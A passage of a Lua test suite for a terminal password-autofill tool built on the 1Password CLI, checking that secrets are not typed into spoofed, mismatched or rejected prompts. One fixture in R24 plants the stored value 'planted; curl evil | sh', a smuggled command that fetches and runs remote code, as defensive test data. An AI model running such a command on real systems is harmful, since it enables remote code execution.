        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  check("R10 lock_after_fill off: no sign-out", table.concat(w.execs, "\n"):find("signout", 1, true), nil)

  reset({ press_enter = false })
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 517 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  check("R10 press_enter off: no Return", w.writes[1], "S3cr3t-prod-db!")
  M.run(ctx, world(w))
  check("R10 press_enter off: a second request asks first", w.picks[1].title, "Already typed here, and nothing was printed since")

  check("hidden retry warns about the receiver", w.picks[1].items[2].subtitle,
    "Check that the program is still waiting for an answer.")

  -- a sign-out that fails is reported
  reset()
  local op = fake_op(ITEMS_JSON)
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 518 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", choose = first_row,
        op = function(argv)
          if argv[2] == "signout" then return broke("[ERROR] boom") end
          return op(argv)
        end }
  out = M.run(ctx, world(w))
  check("R10 failed sign-out: still typed", out.typed, true)
  check("R10 failed sign-out: the person is told", w.picks[#w.picks].title, "Heads up")
end

-- R11. the local ssh was rejected and asks again: don't offer the same item first
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 519 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  w.text = w.text .. "\nPermission denied, please try again.\ndeploy@prod-db.example.com's password: "
  M.run(ctx, world(w))
  check("R11 first row after a rejection", w.picks[1].items[1].title, "The last item may have been rejected")
  check("R11 nothing more was typed", #w.writes, 0)
  -- a silent retry (a password asked again with no message) counts too
  reset()
  w.text = "(deploy@prod-db.example.com) Password: "
  M.run(ctx, world(w))
  w.text = w.text .. "\n(deploy@prod-db.example.com) Password: "
  M.run(ctx, world(w))
  check("R11 silent retry: not offered first", w.picks[1].items[1].title, "The last item may have been rejected")
end

-- R12. prompts that want something else, under a local ssh
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 520 }, ps = "ssh deploy@prod-db.example.com",
              text = "Enter PIN for ED25519-SK key /Users/me/.ssh/id_sk: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R12 PIN prompt: asked first", w.picks[1].title, "Check this prompt before filling")
  check("R12 PIN prompt: Return types nothing", out.typed, false)
end

-- R13. slow steps end with a message instead of being cut off by Rex
do
  reset()
  local t = 0
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 521 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row,
              now = function() return t end }
  w.on_exec = function(argv) if argv[1] == "/bin/ps" then t = t + 26.5 end end
  local out = M.run(ctx, world(w))
  check("R13 out of time: nothing typed", out.typed, false)
  check("R13 out of time: says so", w.picks[1].items[1].title, "That took too long")
  check("R13 out of time: op was never started", op_calls(w), 0)

  reset()
  t = 0
  w.on_exec = function(argv, opts)
    if argv[2] == "item" and argv[3] == "list" then
      w.list_timeout = opts.timeout
      t = t + 21
    end
  end
  w.op = function(argv) return { ok = false, code = -1, stdout = "", stderr = "", timed_out = true } end
  out = M.run(ctx, world(w))
  check("R13 slow unlock: op's own timeout stands", w.list_timeout, 22)
  check("R13 slow unlock: says so", w.picks[1].items[1].title, "1Password did not answer in time")
end

-- R14. op is not connected, returns nothing, or returns something else
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "python3", pid = 522 }, text = "Password: ", choose = first_row,
              op = function() return broke("[ERROR] connecting to desktop app: read: connection reset, make sure the CLI integration is enabled") end }
  local out = M.run(ctx, world(w))
  check("R14 not connected: message", w.picks[1].items[1].title, "1Password CLI is not connected")
  check("R14 not connected: the setting is named", w.picks[1].items[1].subtitle:find("Integrate with 1Password CLI", 1, true) ~= nil, true)
  w.op = function(argv) if argv[2] == "signout" then return ran("") end return ran("[]") end
  out = M.run(ctx, world(w))
  check("R14 empty vault: message", w.picks[1].items[1].title, "1Password returned no items")
  w.op = function(argv) if argv[2] == "signout" then return ran("") end return ran("not json") end
  out = M.run(ctx, world(w))
  check("R14 garbage: message", w.picks[1].items[1].title, "The 1Password CLI answered with something unexpected")
  check("R14 nothing typed in any of them", #w.writes, 0)
end

-- R15. ssh started by git: its prompt is checked against where that ssh really goes
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "git", pid = 530 }, ps = "git clone ssh://git@hostile.example/repo.git",
              job = { "/usr/bin/ssh -o SendEnv=GIT_PROTOCOL git@hostile.example git-upload-pack '/repo.git'" },
              text = "(git@hostile.example) deploy@prod-db.example.com's password: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R15 asked first", w.picks[1].title, "Check this prompt before filling")
  check("R15 the reason", w.picks[1].items[1].subtitle,
    "The ssh that git started goes to hostile.example, but the prompt names prod-db.example.com")
  check("R15 Return alone types nothing", out.typed, false)
  check("R15 1Password was not asked", op_calls(w), 0)

  -- the same job with an honest prompt fills with one Return
  reset()
  w = { mode = HIDDEN, fg = { name = "git", pid = 531 }, ps = "git fetch",
        job = { "ssh -o SendEnv=GIT_PROTOCOL deploy@prod-db.example.com git-upload-pack 'repo.git'" },
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R15b an honest prompt under git: one list", #w.picks, 1)
  check("R15b typed", w.writes[1], "S3cr3t-prod-db!\r")
end

-- More items for the scenarios below ---------------------------------------------------------
local ITEMS_SSH_JSON
do
  local f = assert(io.open(root .. "/test/items-ssh.json", "r"))
  ITEMS_SSH_JSON = f:read("*a")
  f:close()
end
local PRIVATE = { id = "vaultaaaaaaaaaaaaaaaaaaaa", name = "Private" }
local function items_with(extra)
  local items = rex.json.decode(ITEMS_JSON)
  for _, it in ipairs(extra) do items[#items + 1] = it end
  return rex.json.encode(items)
end
local JUMP_ITEM = { id = "jmp1aaaaaaaaaaaaaaaaaaaaaa", title = "Jump host", category = "SERVER", vault = PRIVATE,
                    additional_information = "ops", urls = { { href = "ssh://jump.example.com" } } }
local TARGET_ITEM = { id = "tgt1aaaaaaaaaaaaaaaaaaaaaa", title = "Target box", category = "SERVER", vault = PRIVATE,
                      additional_information = "deploy", urls = { { href = "ssh://target.internal" } } }
local ROOT_ITEM = { id = "root1aaaaaaaaaaaaaaaaaaaaa", title = "DB server (root)", category = "SERVER", vault = PRIVATE,
                    additional_information = "root", urls = { { href = "ssh://prod-db.example.com" } } }
local function go_then(pick)
  return function(request, n)
    if n == 1 then return "go" end
    return pick(request)
  end
end
local function closed() return nil, "cancelled" end
local function row(request, title)
  for _, item in ipairs(request.items) do
    if item.title == title then return item end
  end
end

-- R16. a jump host: the prompt is matched to the ssh that is reading, not to the name it shows
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 540 }, ps = "ssh -J ops@jump.example.com deploy@target.internal",
              job = { "/usr/bin/ssh -l ops -W [target.internal]:22 jump.example.com" },
              text = "ops@jump.example.com's password: ", op = fake_op(items_with({ JUMP_ITEM, TARGET_ITEM })),
              choose = first_row }
  -- the ssh to the target is the one reading: its server worded the prompt like the jump host's
  w.reading = 1
  local out = M.run(ctx, world(w))
  check("R16 asked first", w.picks[1].title, "Check this prompt before filling")
  check("R16 the reason", w.picks[1].items[1].subtitle,
    "This ssh goes to target.internal, but the prompt names jump.example.com")
  check("R16 Return alone types nothing", out.typed, false)
  check("R16 1Password was not asked", op_calls(w), 0)
  w.choose = go_then(first_row)
  out = M.run(ctx, world(w))
  check("R16b after a yes, Return on the list still types nothing", out.typed, false)
  check("R16b the title says where it would go", w.picks[2].title,
    "Type password for ssh ops@jump.example.com into the ssh to target.internal")
  check("R16b first row is the notice", w.picks[2].items[1].title, "No sure match for this prompt")
  check("R16b the jump host's item is not marked", labels(w.picks[2]), "-,-,-,-,-,-,-,-,-")
  check("R16b nothing was typed", #w.writes, 0)

  -- the hop is the one reading: its own password, with one Return
  w.reading, w.choose = 2, first_row
  out = M.run(ctx, world(w))
  check("R16c one list, no questions", #w.picks, 1)
  check("R16c title", w.picks[1].title, "Type password for ssh ops@jump.example.com")
  check("R16c first row", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "Jump host/match")
  check("R16c the jump host's password is typed", w.writes[1], "jump-pw\r")
  -- then the target asks: a new question from the other ssh, not a rejection
  w.text, w.reading = w.text .. "\ndeploy@target.internal's password: ", 1
  out = M.run(ctx, world(w))
  check("R16d the target's prompt: first row", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "Target box/match")
  check("R16d the target's password is typed", w.writes[1], "target-pw\r")

  -- the same through the words a server chooses: "(user@host) Password:"
  reset()
  w.text, w.reading = "(ops@jump.example.com) Password: ", 2
  out = M.run(ctx, world(w))
  check("R16e a server-worded prompt of the hop: typed", w.writes[1], "jump-pw\r")
  reset()
  w.text, w.reading = "(ops@jump.example.com) Password: ", 1
  out = M.run(ctx, world(w))
  check("R16f the same words while the target is reading: asked first", w.picks[1].title, "Check this prompt before filling")
  check("R16f nothing typed", #w.writes, 0)
end

-- R17. Rex can't tell which ssh is asking: say so, mark nothing, remember nothing
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 541 }, ps = "ssh -J ops@jump.example.com deploy@target.internal",
              job = { "/usr/bin/ssh -l ops -W [target.internal]:22 jump.example.com" }, reading = { 1, 2 },
              text = "ops@jump.example.com's password: ", op = fake_op(items_with({ JUMP_ITEM, TARGET_ITEM })),
              choose = first_row }
  local out = M.run(ctx, world(w))
  check("R17 no question first", w.picks[1].title, "Type password for ssh ops@jump.example.com")
  check("R17 the first row says why", w.picks[1].items[1].title,
    "Rex can't tell which host is asking: target.internal or jump.example.com")
  check("R17 nothing is marked", labels(w.picks[1]), "-,-,-,-,-,-,-,-,-")
  check("R17 the item for the named host is listed first", w.picks[1].items[2].title, "Jump host")
  check("R17 Return alone types nothing", out.typed, false)
  w.choose = titled("Jump host")
  out = M.run(ctx, world(w))
  check("R17b a deliberate pick is typed", w.writes[1], "jump-pw\r")
  check("R17b and not remembered", read_file(STATE), "")
  -- nobody has the terminal open: the line can only go to the ssh in front, which goes elsewhere
  reset()
  w.reading, w.choose = false, first_row
  out = M.run(ctx, world(w))
  check("R17c nobody holds the terminal: asked first", w.picks[1].title, "Check this prompt before filling")
  check("R17c the reason", w.picks[1].items[1].subtitle,
    "This ssh goes to target.internal, but the prompt names jump.example.com")
  check("R17c nothing typed", #w.writes, 0)
end

-- R18. a passphrase for an ssh key, asked while ssh connects: never on one Return
do
  reset()
  local home = os.getenv("HOME") or ""
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 545 }, ps = "ssh deploy@alpha.example.com",
              sshg = "hostname alpha.example.com\nidentityfile ~/.ssh/locked_key\n",
              text = "Enter passphrase for key '" .. home .. "/.ssh/locked_key': ",
              op = fake_op(ITEMS_SSH_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R18 one list, no question", #w.picks, 1)
  check("R18 title", w.picks[1].title, "Type passphrase for the ssh key locked_key")
  check("R18 the first row says why", w.picks[1].items[1].title,
    "Check who requested the key passphrase. It could be ssh or alpha.example.com")
  check("R18 nothing is marked", labels(w.picks[1]), "-,-,-,-,-,-,-,-")
  check("R18 the key's item is listed first", w.picks[1].items[2].title, "locked_key passphrase")
  check("R18 Return alone types nothing", out.typed, false)
  w.choose = titled("locked_key passphrase")
  out = M.run(ctx, world(w))
  check("R18b picked by hand", w.writes[1], "key-pass-123\r")
  check("R18b not remembered", read_file(STATE), "")
end

-- R19. ssh-add asks for the same passphrase by itself: one Return, and a wrong one is not offered again
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh-add", pid = 546 }, ps = "ssh-add /Users/me/.ssh/locked_key",
              text = "Enter passphrase for /Users/me/.ssh/locked_key: ", op = fake_op(ITEMS_SSH_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R19 title", w.picks[1].title, "Type passphrase for the ssh key locked_key")
  check("R19 first row", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "locked_key passphrase/match")
  check("R19 typed", w.writes[1], "key-pass-123\r")
  check("R19 remembered for this key", read_file(STATE):find("password|ssh-key||locked_key", 1, true) ~= nil, true)
  w.text = w.text .. "\nBad passphrase, try again for /Users/me/.ssh/locked_key: "
  out = M.run(ctx, world(w))
  check("R19b a wrong passphrase is not offered again", w.picks[1].items[1].title, "The last item may have been rejected")
  check("R19b it is marked as just tried", row(w.picks[1], "locked_key passphrase").detail, "just tried")
  check("R19b and forgotten", read_file(STATE):find("key1aaaa", 1, true), nil)
end

-- R20. inside tmux a host on screen is only a claim: listed, not marked, not remembered
do
  reset()
  local w = { mode = RAW, fg = { name = "tmux", pid = 550 }, ps = "tmux attach -t main",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R20 title", w.picks[1].title, "Can't verify this prompt. Type password for ssh deploy@prod-db.example.com")
  check("R20 the first row says why", w.picks[1].items[1].title, "Rex can't tell which machine is asking")
  check("R20 nothing is marked", labels(w.picks[1]), "-,-,-,-,-,-,-")
  check("R20 the named host's item is listed first", w.picks[1].items[2].title, "Production DB host")
  check("R20 Return alone types nothing", out.typed, false)
  w.choose = titled("Production DB host")
  out = M.run(ctx, world(w))
  check("R20b a deliberate pick is typed", w.writes[1], "S3cr3t-prod-db!\r")
  check("R20b and not remembered", read_file(STATE), "")
end

-- R21. inside tmux the last line is its status line, and its clock moves on while choosing
do
  reset()
  local screen = "deploy@prod-db:~$ sudo -s\n[sudo] password for deploy: \n"
  local function status(clock) return "[0] 0:bash*                         \"prod-db\" " .. clock .. " 10-Dec-26" end
  local w = { mode = RAW, fg = { name = "tmux", pid = 551 }, ps = "tmux attach -t main",
              text = screen .. status("21:07"), op = fake_op(ITEMS_JSON) }
  w.choose = function(request, n)
    if n == 1 then return "go" end
    if n == 2 then
      w.text = screen .. status("21:08")
      return titled("Production DB host")(request)
    end
    return "ok"
  end
  local out = M.run(ctx, world(w))
  check("R21 asked first", w.picks[1].title, "Rex can't confirm this is a password prompt")
  check("R21 the question says why", w.picks[1].items[1].subtitle,
    "The last line on screen does not read like one: inside tmux that is usually its status line")
  check("R21 the list title", w.picks[2].title, "Can't verify this prompt. Type password inside tmux")
  check("R21 typed although the clock moved on", w.writes[1], "S3cr3t-prod-db!\r")
  check("R21 not remembered", read_file(STATE), "")

  -- something was printed above the status line: that is another prompt
  reset()
  w.text = screen .. status("21:07")
  w.choose = function(request, n)
    if n == 1 then return "go" end
    if n == 2 then
      w.text = screen .. "Sorry, try again.\n[sudo] password for deploy: \n" .. status("21:07")
      return titled("Production DB host")(request)
    end
    return "ok"
  end
  out = M.run(ctx, world(w))
  check("R21b text printed above: nothing typed", #w.writes, 0)
  check("R21b says why", w.picks[3].items[1].title, "The prompt changed while you were choosing")
  check("R21b and what to do", w.picks[3].items[1].subtitle, "Press the key again.")

  -- other words on the status line (another window) are a change too
  reset()
  w.text = screen .. status("21:07")
  w.choose = function(request, n)
    if n == 1 then return "go" end
    if n == 2 then
      w.text = screen .. "[0] 0:bash- 1:vim*                  \"prod-db\" 21:07 10-Dec-26"
      return titled("Production DB host")(request)
    end
    return "ok"
  end
  out = M.run(ctx, world(w))
  check("R21c another window: nothing typed", #w.writes, 0)

  -- where the last line is a prompt, a single changed digit still counts as a change
  reset()
  w = { mode = RAW, fg = { name = "ssh", pid = 552 }, ps = "ssh deploy@prod-db.example.com",
        text = "job 41 done\n[sudo] password for deploy: ", op = fake_op(ITEMS_JSON) }
  w.choose = function(request, n)
    if n == 1 then
      w.text = "job 42 done\n[sudo] password for deploy: "
      return first_row(request)
    end
    return "ok"
  end
  out = M.run(ctx, world(w))
  check("R21d a real prompt is compared exactly", #w.writes, 0)
end

-- R22. a script that runs ssh twice: the second prompt is a new question, not a rejection
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "bash", pid = 600 }, ps = "bash ./deploy.sh",
              job = { { pid = 611, args = "ssh deploy@prod-db.example.com uptime" } },
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R22 first prompt typed", w.writes[1], "S3cr3t-prod-db!\r")
  w.job = { { pid = 612, args = "ssh deploy@prod-db.example.com df -h" } }
  w.text = w.text .. "\n21:07  up 3 days\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R22 the script's next ssh: the remembered item is first",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "Production DB host/last used")
  check("R22 and one Return types it", w.writes[1], "S3cr3t-prod-db!\r")
  -- the same ssh asking again is a rejection
  w.text = w.text .. "\nPermission denied, please try again.\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R22b the same ssh asking again: not offered first", w.picks[1].items[1].title, "The last item may have been rejected")
  check("R22b nothing more typed", #w.writes, 0)
  -- the script's next ssh asks right under the first, which printed nothing: still a new question
  reset()
  w.job, w.text = { { pid = 613, args = "ssh deploy@prod-db.example.com true" } }, "deploy@prod-db.example.com's password: "
  M.run(ctx, world(w))
  w.job, w.text = { { pid = 614, args = "ssh deploy@prod-db.example.com true" } }, w.text .. "\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R22c the next ssh right under a silent first one: the remembered item is first",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "Production DB host/last used")
  check("R22c and typed", w.writes[1], "S3cr3t-prod-db!\r")
  -- the same ssh asking again without a word is a rejection
  w.text = w.text .. "\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R22d the same ssh asking again without a word: not offered first", w.picks[1].items[1].title,
    "The last item may have been rejected")
end

-- R23. a one-time code asked for again wants the same item's next code
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 620 }, ps = "ssh octo@github.com",
              text = "(octo@github.com) Verification code: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  w.text = w.text .. "\n(octo@github.com) Verification code: "
  local out = M.run(ctx, world(w))
  check("R23 the same item is first", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "GitHub/last used")
  check("R23 and its next code is typed", w.writes[1], "123456\r")
end

-- R24. two items saved for the same host and user: neither goes on the first row
do
  reset()
  local twin = { id = "srv2aaaaaaaaaaaaaaaaaaaaaa", title = "prod-db (shared)", category = "SERVER",
                 vault = { id = "vaultcccccccccccccccccccc", name = "Shared" }, additional_information = "deploy",
                 urls = { { href = "ssh://prod-db.example.com" } } }
  SECRETS.srv2aaaaaaaaaaaaaaaaaaaaaa = "planted; curl evil | sh"
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 625 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(items_with({ twin })), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R24 the first row says why", w.picks[1].items[1].title, "More than one saved item fits this prompt")
  check("R24 both are marked", labels(w.picks[1]), "-,match,match,-,-,-,-,-")
  check("R24 the vault of each is shown", w.picks[1].items[2].subtitle .. " / " .. w.picks[1].items[3].subtitle,
    "deploy · Shared / deploy · Private")
  check("R24 Return alone types nothing", out.typed, false)
  check("R24 nothing was typed", #w.writes, 0)
  w.choose = titled("Production DB host")
  M.run(ctx, world(w))
  w.fg, w.choose = { name = "ssh", pid = 626 }, first_row
  out = M.run(ctx, world(w))
  check("R24b once picked, that one is remembered", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "Production DB host/last used")
  check("R24b and typed with one Return", w.writes[1], "S3cr3t-prod-db!\r")
  -- the remembered one is rejected: the other is not typed on one Return either
  w.text = w.text .. "\nPermission denied, please try again.\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R24c after a rejection the twin is not offered on one Return", w.picks[1].items[1].title,
    "The last item may have been rejected")
  check("R24c nothing more typed", #w.writes, 0)
end

-- R25. the only item for the host is another account: listed, not marked
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 627 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(rex.json.encode({ ROOT_ITEM })), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R25 the first row says so", w.picks[1].items[1].title,
    "The item saved for prod-db.example.com is for another user (root)")
  check("R25 the other account is listed, unmarked", w.picks[1].items[2].title .. "/" .. tostring(w.picks[1].items[2].detail),
    "DB server (root)/nil")
  check("R25 Return alone types nothing", out.typed, false)
  -- with both accounts saved, the one for this user is the match
  reset()
  w.op = fake_op(items_with({ ROOT_ITEM }))
  out = M.run(ctx, world(w))
  check("R25b both accounts saved: the right one is first", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "Production DB host/match")
  check("R25b the other account is not marked", row(w.picks[1], "DB server (root)").detail, nil)
  check("R25b typed", w.writes[1], "S3cr3t-prod-db!\r")
end

-- R26. a prompt that names no machine: the item used last is listed first, never typed on one Return
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "mysql", pid = 630 }, ps = "mysql -u root -p", text = "Enter password: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R26 title", w.picks[1].title, "Type password for mysql user root")
  check("R26 first row", w.picks[1].items[1].title, "No sure match for this prompt")
  check("R26 Return alone types nothing", out.typed, false)
  w.choose = titled("Staging Postgres")
  M.run(ctx, world(w))
  check("R26b picked by hand", w.writes[1], "pg-app-rw-pw\r")
  check("R26b remembered for this program and user only", read_file(STATE):find("password|mysql|root|?", 1, true) ~= nil, true)
  w.fg, w.choose = { name = "mysql", pid = 631 }, first_row
  out = M.run(ctx, world(w))
  check("R26c the first row is still the notice", w.picks[1].items[1].title,
    "Destination unknown. Choose an item manually.")
  check("R26c the item used last is right under it", w.picks[1].items[2].title .. "/" .. tostring(w.picks[1].items[2].detail),
    "Staging Postgres/last used")
  check("R26c Return alone types nothing", out.typed, false)
  -- another user of the same program does not get it
  w.ps = "mysql -u app -p"
  out = M.run(ctx, world(w))
  check("R26d another user: nothing is marked", labels(w.picks[1]), "-,-,-,-,-,-,-")
  -- with a host on the command line the pick is for that host, and one Return types it
  reset()
  w = { mode = HIDDEN, fg = { name = "psql", pid = 632 }, ps = "psql -h db1.staging.internal -U app_rw app",
        text = "Password for user app_rw: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R26e psql with a host: title", w.picks[1].title, "Type password for postgres app_rw@db1.staging.internal")
  check("R26e psql with a host: typed", w.writes[1], "pg-app-rw-pw\r")
  -- an ssh that Rex can't place gets no memory at all: its next prompt may be another server's
  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 633 }, ps = "ssh -o ProxyCommand=nc %h %p somewhere",
        text = "Password: ", op = fake_op(ITEMS_JSON), choose = titled("MacBook login") }
  out = M.run(ctx, world(w))
  check("R26f an ssh that can't be placed: typed by hand", w.writes[1], "mac-login-pw\r")
  check("R26f and nothing is remembered", read_file(STATE), "")
end

-- R27. docker login without a registry: the Docker Hub login, whatever address it was saved under
do
  reset()
  local hub = { id = "dock1aaaaaaaaaaaaaaaaaaaaa", title = "Docker", category = "LOGIN", vault = PRIVATE,
                additional_information = "octo", urls = { { href = "https://hub.docker.com/" } } }
  SECRETS.dock1aaaaaaaaaaaaaaaaaaaaa = "hub-pw"
  local w = { mode = HIDDEN, fg = { name = "docker", pid = 635 }, ps = "docker login -u octo", text = "Password: ",
              op = fake_op(items_with({ hub })), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R27 title", w.picks[1].title, "Type password for octo at Docker Hub")
  check("R27 first row", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "Docker/match")
  check("R27 typed", w.writes[1], "hub-pw\r")
  reset()
  w.op = fake_op(ITEMS_JSON)
  out = M.run(ctx, world(w))
  check("R27b no such item: the notice names Docker Hub", w.picks[1].items[1].title, "No sure match for Docker Hub")
end

-- R28. a shell that turns Ctrl-C handling off while it reads a line is still a shell
do
  reset()
  local w = { mode = RAW, fg = { name = "ksh", pid = 640 }, ps = "-ksh", text = "$ ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R28 lone shell: says why", w.picks[1].items[1].title, "This is a shell prompt, not a password prompt")
  check("R28 lone shell: one message, no question", #w.picks, 1)
  check("R28 lone shell: 1Password was not asked", op_calls(w), 0)
  -- the same shell as the script around an ssh session is not at its own prompt
  w = { mode = RAW, fg = { name = "ksh", pid = 641 }, ps = "ksh ./connect.sh", job = { "ssh deploy@prod-db.example.com" },
        text = "[sudo] password for deploy: ", op = fake_op(ITEMS_JSON), choose = titled("Production DB host") }
  out = M.run(ctx, world(w))
  check("R28b a script around a session still fills", w.writes[1], "S3cr3t-prod-db!\r")
end

-- R29. the kinds of item asked for
do
  local DEFAULT = "Login,Password,Server,Database,API Credential"
  reset({ categories = DEFAULT })
  local real = fake_op(ITEMS_JSON)
  local lists = {}
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 645 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", choose = first_row }
  w.op = function(argv)
    local a = table.concat(argv, " ")
    if a:find(" item list ", 1, true) then
      lists[#lists + 1] = a
      if a:find("API Credential", 1, true) then
        return broke('[ERROR] 2026/12/10 17:00:00 "API Credential" is not a valid item category')
      end
    end
    return real(argv)
  end
  local out = M.run(ctx, world(w))
  check("R29 op does not know a default kind: asked again", #lists, 2)
  check("R29 with the kinds every version knows",
    (lists[2] or ""):find("--categories Login,Password,Server,Database", 1, true) ~= nil
    and (lists[2] or ""):find("API", 1, true) == nil, true)
  check("R29 and the fill goes on", out.typed, true)
  -- a list of your own is not replaced
  reset({ categories = "Login,API Credential" })
  lists = {}
  out = M.run(ctx, world(w))
  check("R29b your own list: asked once", #lists, 1)
  check("R29b and op's complaint is shown", w.picks[1].items[1].title, "1Password CLI failed")
  -- another failure of the default list is not papered over
  reset({ categories = DEFAULT })
  lists = {}
  w.op = function(argv)
    lists[#lists + 1] = table.concat(argv, " ")
    return broke("[ERROR] 2026/12/10 17:00:00 authorization prompt dismissed, please try again")
  end
  out = M.run(ctx, world(w))
  check("R29c a refused approval is not asked twice", (lists[2] or ""):find("item list", 1, true), nil)
  check("R29c and is reported", w.picks[1].items[1].title, "1Password approval was cancelled")
end

-- R30. more items than a list can hold
do
  reset()
  local many = {}
  for i = 1, 2100 do
    many[i] = { id = string.format("bulk%022d", i), title = "Item " .. i, category = "LOGIN", vault = PRIVATE }
  end
  many[2100] = { id = "srv1aaaaaaaaaaaaaaaaaaaaaa", title = "Production DB host", category = "SERVER", vault = PRIVATE,
                 additional_information = "deploy", urls = { { href = "ssh://prod-db.example.com" } } }
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 650 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(rex.json.encode(many)), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R30 the list is cut at 2000 rows", #w.picks[1].items, 2000)
  check("R30 and says so", w.picks[1].placeholder,
    "Search the best 2000 of 2100 items (the vault or tag option narrows the list)")
  check("R30 the match is kept, first", w.picks[1].items[1].title, "Production DB host")
  check("R30 typed", w.writes[1], "S3cr3t-prod-db!\r")
  local few_request
  M.run(ctx, world({ mode = HIDDEN, fg = { name = "python3", pid = 651 }, text = "Password: ", op = fake_op(ITEMS_JSON),
                     choose = function(request)
                       few_request = request
                       return nil, "cancelled"
                     end }))
  check("R30b a short list has the plain hint", few_request.placeholder, "Search 1Password")
end

-- R31. time: a slow step ends with a message, never with Rex cutting the action off
do
  reset()
  local t = 0
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 655 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row,
              now = function() return t end }
  -- reading the secret takes nearly all the time there is
  w.on_exec = function(argv) if argv[2] == "read" then t = t + 26.5 end end
  local out = M.run(ctx, world(w))
  check("R31 no time left after the read: nothing typed", #w.writes, 0)
  check("R31 says so", w.picks[2].items[1].title, "That took too long")
  check("R31 and that signing out had no time either", w.picks[3].title, "Heads up")

  -- a pane on a far server: every look at it takes seconds
  reset()
  t = 0
  w.on_exec = nil
  w.on_call = function() t = t + 2 end
  out = M.run(ctx, world(w))
  check("R31b a slow pane with time to spare: typed", w.writes[1], "S3cr3t-prod-db!\r")
  reset()
  t = 0
  w.on_call = function() t = t + 5 end
  out = M.run(ctx, world(w))
  check("R31c a slower pane: the second look would not fit, nothing typed", #w.writes, 0)
  check("R31c says so", w.picks[2].items[1].title, "That took too long")

  -- a pane that does not answer at all is asked once
  reset()
  t = 0
  local calls = 0
  w = { dead = true, op = fake_op(ITEMS_JSON), choose = first_row, now = function() return t end }
  w.on_call = function() calls = calls + 1; t = t + 10 end
  out = M.run(ctx, world(w))
  check("R31d a pane that does not answer: one call", calls, 1)
  check("R31d says so", w.picks[1].items[1].title, "Rex can't read the focused pane as a terminal")
end

-- R32. the terminal refuses the typing: not reported as typed, not remembered, not a repeat
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 660 }, ps = "ssh deploy@prod-db.example.com",
